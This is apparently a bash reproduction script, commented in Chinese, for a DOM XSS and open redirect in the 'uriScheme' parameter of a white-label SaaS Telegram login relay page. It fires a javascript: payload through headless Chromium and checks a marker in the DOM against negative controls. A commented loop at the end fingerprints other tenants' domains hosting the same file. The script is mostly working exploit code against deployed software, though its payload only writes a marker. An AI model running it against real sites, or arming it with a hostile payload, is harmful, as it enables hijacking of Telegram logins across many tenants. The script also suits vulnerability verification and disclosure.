#!/usr/bin/env bash
# 白标 SaaS Telegram 登录中转页 uriScheme DOM XSS / 开放跳转 —— 复现脚本
# 用法: ./tg_actions_urischeme_domxss.sh tglogin.example.com
# 依赖: curl, chromium (或 chromium-browser / google-chrome), grep, md5sum
set -u
TG="${1:?usage: $0 <tgDomain e.g. tglogin.example.com>}"
BASE="https://${TG}/public/actions.html"
MARK="ZZQ9X7DOMXSS$(date +%s)"

echo "== [1] 取页面 + 看响应头（判据: 200/约4297B/无 CSP/ACAO:*）"
curl -sk --noproxy '*' -D headers.txt -o actions.html "$BASE"
head -20 headers.txt
grep -i -E 'content-security-policy|access-control-allow-origin|etag' headers.txt || true
wc -c actions.html
md5sum actions.html

echo "== [2] 定位 sink（应看到 window.location.href = e + n + hash，e = payload.uriScheme）"
grep -n -E "uriScheme|createURIScheme|createWindowOpen|location\.href|\.open\(" actions.html || echo "!! 未命中预期 sink，确认是否同一静态包"

echo "== [3] 触发：javascript: 写 DOM 标记"
CHROME="$(command -v chromium || command -v chromium-browser || command -v google-chrome)"
"$CHROME" --headless=new --no-sandbox --no-proxy-server --disable-gpu \
  --virtual-time-budget=6000 \
  --export-dom "${BASE}?uriScheme=javascript:document.body.append('${MARK}')//" > dom2.txt 2>/dev/null
if grep -q "$MARK" dom2.txt; then echo "[+] 命中: 标记出现在 DOM（md5 $(md5sum dom2.txt | cut -d' ' -f1)）"; else echo "[-] 未命中标记"; fi

echo "== [4] 阴性对照 a: uriScheme=https:foo（只跳转，不应出现标记）"
"$CHROME" --headless=new --no-sandbox --no-proxy-server --disable-gpu \
  --virtual-time-budget=6000 \
  --export-dom "${BASE}?uriScheme=https:foo" > dom3.txt 2>/dev/null
grep -q "$MARK" dom3.txt && echo "[!] 对照被污染" || echo "[+] 对照干净（md5 $(md5sum dom3.txt | cut -d' ' -f1)）"

echo "== [5] 阴性对照 b: 不带参数原页"
"$CHROME" --headless=new --no-sandbox --no-proxy-server --disable-gpu \
  --virtual-time-budget=6000 --export-dom "$BASE" > dom0.txt 2>/dev/null
grep -q "$MARK" dom0.txt && echo "[!] 对照被污染" || echo "[+] 对照干净（md5 $(md5sum dom0.txt | cut -d' ' -f1)）"

echo "== [6] 全族复用判定：对其它租户 tgDomain 取同一路径比对 md5/etag"
# for h in tglogin.other1.com tg.other2.net; do curl -sk --noproxy '*' "https://$h/public/actions.html" | md5sum; done